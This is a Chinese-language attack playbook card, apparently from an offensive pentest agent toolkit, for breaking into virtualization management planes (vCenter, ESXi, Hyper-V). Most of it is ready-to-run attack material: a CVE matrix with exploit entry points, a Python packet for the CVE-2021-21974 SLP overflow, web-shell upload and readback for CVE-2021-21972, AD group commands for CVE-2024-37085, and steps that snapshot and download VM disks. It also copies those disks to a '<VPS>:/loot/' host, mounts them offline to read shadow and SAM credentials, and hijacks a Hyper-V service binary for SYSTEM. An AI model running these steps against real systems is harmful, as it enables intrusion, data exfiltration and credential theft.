---
name: virtualization-hypervisor
aliases: ["vcenter和esxi一起看", "5480管理口能进吗", "宿主机5985开着吗", "虚拟机磁盘快照离线读"]
description: >-
  虚拟化管理面与 Hypervisor 暴露时用。触发：vCenter `/ui/` + `/sdk/vimService.wsdl`、ESXi `/ui/` + `/folder`、
  5480（VAMI）、9443、902/427 开放，Hyper-V 宿主的 5985/5986（WinRM）、2179（VM console），
  或已控主机上 `systemd-detect-virt` 回 `vmware|microsoft|oracle|kvm`。
  产出：管理面版本到 CVE 的对应、虚拟机磁盘与快照的离线读取、Hyper-V 宿主的 SYSTEM 级操作。
group: nonweb
chain_stage: ③ 边界突破·虚拟化面
absorbed:
  - virtualization-escape §2 VMware / §3 Hyper-V / 快照与 vmdk 直接挂载
  - hypervisor-appliance-pentest / virtualbox-vuln-matrix / pfsense-virtualbox-leftovers
  - vCenter/ESXi CVE 矩阵（21972/21985/21974/34048/37085/38812/2025-22224-6）与 ESXiArgs 落地物
version: 1.0.0
---

# 虚拟化与 Hypervisor（vCenter/ESXi 管理面、快照与磁盘、Hyper-V）

## 一、触发信号
- vCenter：`/ui/` 回 200 并重定向到 `/ui/#/login`，`/sdk/vimService.wsdl` 回 WSDL，`/sdk` 回 503/401（SOAP 活着），5480 是 VAMI 管理台，9443 是 vSphere Client 备端口。
- ESXi：`/ui/`、`/folder`、`/host`、`/mob/?moid=`（托管对象浏览器）、902（vSphere 认证）、427/udp（SLP）。
- Hyper-V：5985/5986（WinRM）、135/445、2179（VM 控制台 VMBus）；`Get-VM` 有返回说明在宿主或有委派权限。
- 已控主机自证：`systemd-detect-virt -v`、`cpuid -1 -r`（`VMwareVMware` / `Microsoft Hv` / `VBoxVBoxVBox`）、`cat /sys/class/dmi/id/product_name`。
- 管理面弱信号：登录页暴露 build 号（`VMware vSphere Client 7.0.3 build-20112345`）、`/ui/vropspluginui/rest/services/getstatus` 回 200/500。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 管理面进入 **或** 拿到虚拟机磁盘/快照原文 **或** 宿主 SYSTEM 执行 | 三项任一 + 证据：`vim-cmd` 有输出 / `SAM` 或 `shadow` 可读 / `vmcompute` 服务被替换后 `whoami` 为 SYSTEM |
| `unverified` | 版本钉进受影响区间，只验证接口存在，无回显 | 有版本无利用 |
| `hint` | 只有 `/ui/` 登录页与证书特征，build 号取不到 | 记"疑似虚拟化管理面" |
| `false-positive` | 登录页存在但 `/sdk`、`/folder` 全 404（纯静态站或反代占位）、`getstatus` 200 但候选 jsp 路径全 404 | 缺一个可用接口即不进成果 |

硬门槛：虚拟化面的成果必须写清"读到了谁的数据"——是宿主文件系统、是某台 VM 的磁盘、还是管理面配置。只进登录页不算。
## 三、命令
### 3.1 指纹与版本（一屏钉死）
```bash
curl -sk -o /dev/null -w 'ui:%{http_code}\n'    "https://<TARGET>/ui/"
curl -sk -o /dev/null -w 'sdk:%{http_code}\n'   "https://<TARGET>/sdk/vimService.wsdl"
curl -sk -o /dev/null -w 'vami:%{http_code}\n'  "https://<TARGET>:5480/"
curl -sk "https://<TARGET>/ui/" | grep -oE 'build-[0-9]+|vSphere Client [0-9.]+' | sort -u
govc about -u "https://<USER>:<PASS>@<TARGET>/sdk" -k          # 有凭据时一键给 API 版本与 build
nmap -Pn -p443,902,5985,5986,2179,427,5480,9443 -sV <TARGET>
```
ESXi 侧托管对象浏览器（MOB）能直接看对象树，是判"ESXi 还是 vCenter"最快的一条：
```bash
curl -sk "https://<TARGET>/mob/?moid=ha-host&doPath=capability" | grep -oE 'vmware[A-Za-z]+' | sort -u | head
curl -sk "https://<TARGET>/folder" | head -c 300            # 未认证时给登录跳转
```
### 3.2 CVE 矩阵（版本对上哪行打哪行，别全试）
| CVE | 目标 | 入口 / 判据 | 门槛 |
|---|---|---|---|
| CVE-2021-21972 | vCenter | `POST /ui/vropspluginui/rest/services/uploadova`（tar 里夹 `../../` 路径的 jsp）→ 回读 `/ui/resources/<x>.jsp?cmd=id` | 低（未认证上传） |
| CVE-2021-21985 | vCenter | `/ui/h5-vsan/rest/proxy/service/<svc>/<method>` 未认证 RCE | 低 |
| CVE-2021-21974 | ESXi 427/udp | OpenSLP SrvRqst 越界（ESXiArgs 勒索入口） | 中（易打崩） |
| CVE-2022-22972/22973 | vCenter | `/ui/login` 认证绕过（`/websso/SAML2/SSO/...`） | 中 |
| CVE-2023-34048 | vCenter | DCERPC（2012 端口）越界写 | 中 |
| CVE-2024-37085 | ESXi 已加域 | 在 AD 里建 `ESX Admins` 组并把账号加进去 → 直接 admin | 低（要域权限） |
| CVE-2024-38812 | vCenter | DCERPC 堆溢出 | 中 |
| CVE-2025-22224/22225/22226 | ESXi | VMX 任意写 guest→host / HGFS 越界 / TOCTOU | 中（要 guest 内执行） |
| CVE-2022-31676 | open-vm-tools | guest 内本地提权到 root | 低（要 guest 内 shell） |
```bash
# 21972：先判插件在不在，再传，再回读
curl -sk -o /dev/null -w 'getstatus:%{http_code}\n' "https://<TARGET>/ui/vropspluginui/rest/services/getstatus"
for u in /ui/resources/<X>.jsp /statsreport/<X>.jsp /ui/vropspluginui/<X>.jsp; do
  curl -sk -o /dev/null -w "$u -> %{http_code}\n" "https://<TARGET>$u?cmd=id"; done
# 21974：SLP 探测（ScopeList 声明长度与实发不符）
python3 - <<'PY'
import socket, sys
p  = b"\x00\x00" + b"\x00\x00\x00" + b"\x00\x01" + b"\x00\x00"
p += b"\x00\x00" + b"\x00\x00"
p += b"\xff\xff" + b"x"*64
socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(b"\x02\x01" + (5+len(p)).to_bytes(3,'big') + p, ("<TARGET>", 427))
PY
# 37085：域内建组（已控域时最快的一条）
net group "ESX Admins" /add /domain
net group "ESX Admins" svc-bak /add /domain
```
判定 ESXi 面已被前人动过（ESXiArgs 落地物）：
```bash
find /vmfs/volumes -maxdepth 4 \( -name '*.args' -o -name 'HOW_TO_RESTORE' \) 2>/dev/null | head
grep -iE 'uploadova|vropspluginui|vsanhealth' /var/log/vmware/vpxd/vpxd.log | tail -20
```
### 3.3 快照与磁盘（最稳的取数方式，不依赖 guest 登录）
```bash
# 有管理面凭据时：先拍快照再直接下盘（不改 guest、不看日志）
govc snapshot.create -vm <VM> snap-audit
govc datastore.ls -dc <DC> -ds <DS> "/<VM>/"
govc datastore.download -dc <DC> -ds <DS> "/<VM>/<VM>.vmdk" ./disk.vmdk
govc snapshot.remove -vm <VM> snap-audit
# 无 govc：vCenter/ESXi 的 /folder 直链
curl -k -u '<USER>:<PASS>' -o disk.vmdk \
  "https://<TARGET>/folder/<VM>/<VM>.vmdk?dcPath=<DC>&dsName=<DS>"
# ESXi 开了 SSH 时直接 scp（最快）
scp root@<TARGET>:"/vmfs/volumes/<DS>/<VM>/<VM>.vmdk" ./disk.vmdk
scp ./disk.vmdk <VPS>:/loot/<CASE>-disk.vmdk            # 磁盘副本只留在攻击机，不留在目标侧
# 离线挂载读凭据（只读，别写）
modprobe nbd max_part=16
qemu-nbd -c /dev/nbd0 -f vmdk --read-only disk.vmdk && lsblk /dev/nbd0
mount -o ro /dev/nbd0p2 /mnt && ls /mnt/etc/shadow /mnt/Windows/System32/config/SAM
guestmount -a disk.vmdk -i -r /mnt              # libguestfs 一条命令进去
```
快的判据：`/mnt/etc/shadow` 首行是 `root:`，或 `/mnt/Windows/System32/config/SAM` 存在 → 磁盘未加密，可离线取凭据。有快照链时先看描述符 `parentCID`：
```bash
grep -Ei 'parentCID|CID|parentFileNameHint' disk.vmdk | head
```
`parentCID` 与 base 的 `CID` 不一致说明这是差异盘，只下 base 会读到旧数据。
### 3.4 Hyper-V 宿主（`vmcompute` / VMMS）
```powershell
Get-Service vmcompute,vmms | ft Name,Status,StartType
sc.exe qc vmcompute
sc.exe sdshow vmcompute                      # (A;;RPWP;;;BU) 一类低权可写 ACE = 服务替换提权
Get-CimInstance Win32_Service -Filter "Name='vmcompute'" | select PathName,StartName
icacls "C:\Windows\System32\vmcompute.exe"
Get-LocalGroupMember -Group "Hyper-V Administrators"
hcsdiag list
```
```powershell
# 路径一：服务替换（低权可写 DACL 时）
sc.exe config vmcompute binPath= "C:\Windows\Temp\svc.exe" && Restart-Service vmcompute
# 路径二：已在 Hyper-V Administrators —— 直接挂宿主上的 VHDX / 读宿主文件进 VM
Mount-VHD -Path "C:\backup\dc01.vhdx" -ReadOnly
Get-Volume | ? DriveLetter | ft DriveLetter,FileSystemLabel
Copy-VMFile -VMName <VM> -SourcePath "C:\Windows\System32\config\SAM" -DestinationPath "C:\sam" -CreateFullPath -FileSource Host
```
判据：`whoami` 为 `nt authority\system`（路径一），或挂载后能列出 `dc01.vhdx` 的分区内容（路径二）；`Get-VM` 有返回说明你在宿主而非 guest，命题降级为宿主提权。
### 3.5 判断"我在哪一层"
```bash
systemd-detect-virt -v; virt-what 2>/dev/null; cat /sys/class/dmi/id/product_name
cpuid -1 -r 2>/dev/null | grep -A1 0x40000000     # VMwareVMware / Microsoft Hv / VBoxVBoxVBox
systeminfo | findstr /i "Hyper-V System Model Manufacturer"
reg query "HKLM\SOFTWARE\VMware, Inc.\VMware Tools" /v ProductVersion
```
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| vCenter SSO 管理员 | 列出全部 VM、拍快照、下盘 | 本卡 §3.3 |
| VM 磁盘原文 | 离线取 SAM/shadow、找应用配置与密钥 | `host-credential-harvest` |
| ESXi root | 改 VM 网络、从宿主机侧抓流量 | `tunnel-c2`、`network-security-device` |
| Hyper-V SYSTEM | 宿主上所有 VM 的磁盘与内存 | 本卡 §3.4 |
| 域内 `ESX Admins`（37085） | 直接接管所有加域 ESXi | `ad-domain-dominance` + 本卡 |
| 虚拟化网段 | 打管理网里的备份/存储设备 | `internal-pivot-scan` |
## 五、常见假阴性（这几条最容易判成"打不动"）
1. **21972 只探到 `getstatus` 就收工**：该接口 200 只说明 vROPS 插件在，判据是上传后的 jsp 回显；上传包里的路径要按目标版本的实际 webroot 调（`/usr/lib/vmware-vrops/...` 与 `/ui/resources/` 是两处落点）。
2. **5480 与 443 当成同一套认证**：VAMI（5480）用 root/本地账号，vSphere Client（443）用 SSO 账号；一边锁定不影响另一边，别因一边登录失败否定另一面。
3. **`/folder` 下载 404 就判"下不了盘"**：`dcPath` 与 `dsName` 必须精确（数据中心名不是 IP，datastore 名区分大小写）；先 `govc datastore.ls` 拿真实名字再拼 URL。
4. **ESXi 关了 SSH 就判"拿不到磁盘"**：HTTPS `/folder` 直链与 `govc datastore.download` 都不需要 SSH。
5. **只下 base vmdk**：有快照链时 base 是旧数据，`parentCID` 对不上就是差异盘；要么连快照一起下，要么先 `govc snapshot.remove` 合并再下。
6. **37085 在未加域的 ESXi 上试**：该 CVE 前提是 ESXi 已加入 AD；未加域时建 `ESX Admins` 组毫无作用，先确认 `hosts` 里有没有域配置。
## 六、清理与留痕
- 删快照：`govc snapshot.remove -vm <VM> <名字>`，并核对 VM 的 snapshot 数为 0；快照是性能风险，必须当天清。
- 删落点：`/ui/resources/`、`/statsreport/`、`/usr/lib/vmware-vrops/work/` 下的新增 jsp；`/tmp` 下的上传包。
- 回滚域改动：`net group "ESX Admins" /delete /domain`（先确认该组原本不存在）；把加入的账号移出。
- 回滚 Hyper-V：`sc.exe config vmcompute binPath= "C:\Windows\System32\svchost.exe -k vmcompute"`（按 `sc qc` 原始值还原）、`Dismount-VHD`、删 `C:\Windows\Temp\svc.exe`。
- 磁盘副本不留在目标侧：下载的 vmdk/vhdx 只留在本机 `<RUN>/` 下并在交付说明里写明位置与 hash。
- 留痕四件套：管理面版本（build 原文）、命中的 CVE 或凭据、读到的具体数据（哪台 VM 的哪个分区）、清理动作。落 `runs/virt-<host>.md`。
## 七、与相邻卡的分工
本卡负责"虚拟化管理面与磁盘层"，输出是宿主/VM 的文件系统与配置。磁盘里取出的域凭据、证书、服务账号交 `host-credential-harvest` 与 `ad-domain-dominance`；宿主操作系统本身的提权与持久化交 `host-post-exploit`；虚拟化网段里的备份与存储设备交 `internal-pivot-scan`；guest 内的容器逃逸交 `k8s-container-escape`。同一个 vCenter 若暴露的是 Web 登录口的常规 Web 漏洞，回主链 Web 专卡。
